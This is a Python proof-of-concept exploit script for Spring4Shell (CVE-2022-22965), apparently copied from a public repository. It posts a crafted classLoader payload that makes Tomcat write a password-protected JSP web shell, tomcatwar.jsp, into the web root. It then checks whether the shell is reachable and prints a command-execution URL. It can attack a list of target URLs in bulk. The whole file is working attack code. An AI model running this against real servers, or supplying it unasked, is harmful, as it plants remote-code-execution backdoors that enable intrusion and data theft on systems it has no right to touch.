#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# Spring4Shell CVE-2022-22965 POC (from BobTheShoplifter/Spring4Shell-POC)

"""Spring4Shell (CVE-2022-22965) Proof of Concept."""

import argparse
import sys
import time
import urllib3
from threading import Thread
from urllib.parse import urljoin, urlparse

import requests

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


class Exploit(Thread):
    """Spring4Shell exploit thread."""

    def __init__(self, url: str) -> None:
        super().__init__()
        self.url = url

    def run(self) -> None:
        headers = {
            "suffix": "%>//",
            "c1": "Runtime",
            "c2": "<%",
            "DNT": "1",
            "Content-Type": "application/x-www-form-urlencoded",
        }
        data = (
            "class.module.classLoader.resources.context.parent.pipeline.first."
            "pattern=%25%7Bc2%7Di%20if(%22j%22.equals(request.getParameter(%22pwd%22)))"
            "%7B%20java.io.InputStream%20in%20%3D%20%25%7Bc1%7Di.getRuntime().exec"
            "(request.getParameter(%22cmd%22)).getInputStream()%3B%20int%20a%20%3D"
            "%20-1%3B%20byte%5B%5D%20b%20%3D%20new%20byte%5B2048%5D%3B%20while"
            "((a%3Din.read(b))!%3D-1)%7B%20out.println(new%20String(b))%3B%20%7D"
            "%20%7D%20%25%7Bsuffix%7Di"
            "&class.module.classLoader.resources.context.parent.pipeline.first"
            ".suffix=.jsp"
            "&class.module.classLoader.resources.context.parent.pipeline.first"
            ".directory=webapps/ROOT"
            "&class.module.classLoader.resources.context.parent.pipeline.first"
            ".prefix=tomcatwar"
            "&class.module.classLoader.resources.context.parent.pipeline.first"
            ".fileDateFormat="
        )
        try:
            requests.post(
                self.url,
                headers=headers,
                data=data,
                timeout=15,
                allow_redirects=False,
                verify=False,
            )
            time.sleep(3)
            shellurl = urljoin(self.url, "tomcatwar.jsp")
            shellgo = requests.get(
                shellurl, timeout=15, allow_redirects=False, stream=True, verify=False
            )
            if shellgo.status_code == 200:
                print(f"[+] Vulnerable! Webshell: {shellurl}?pwd=j&cmd=whoami")
                return
            parsedurl = urlparse(shellurl)
            rooturl = parsedurl.scheme + "://" + parsedurl.netloc
            shellurlroot = urljoin(rooturl, "tomcatwar.jsp")
            shellgoroot = requests.get(
                shellurlroot,
                timeout=15,
                allow_redirects=False,
                stream=True,
                verify=False,
            )
            if shellgoroot.status_code == 200:
                print(f"[+] Vulnerable! Webshell: {shellurlroot}?pwd=j&cmd=whoami")
            else:
                print(f"[-] Not vulnerable: {self.url}")
        except Exception as e:
            print(f"[-] Error: {e}")


def main() -> None:
    parser = argparse.ArgumentParser(description="Spring4Shell CVE-2022-22965 PoC")
    parser.add_argument("--url", help="Target URL (e.g. http://host:8888/spring-form/greeting)")
    parser.add_argument("--file", help="File with URLs, one per line")
    args = parser.parse_args()

    if args.url:
        Exploit(args.url).run()
    elif args.file:
        with open(args.file) as f:
            urls = [u.strip() for u in f if u.strip()]
        for url in urls:
            Exploit(url).run()
    else:
        parser.print_help()
        sys.exit(1)


if __name__ == "__main__":
    main()
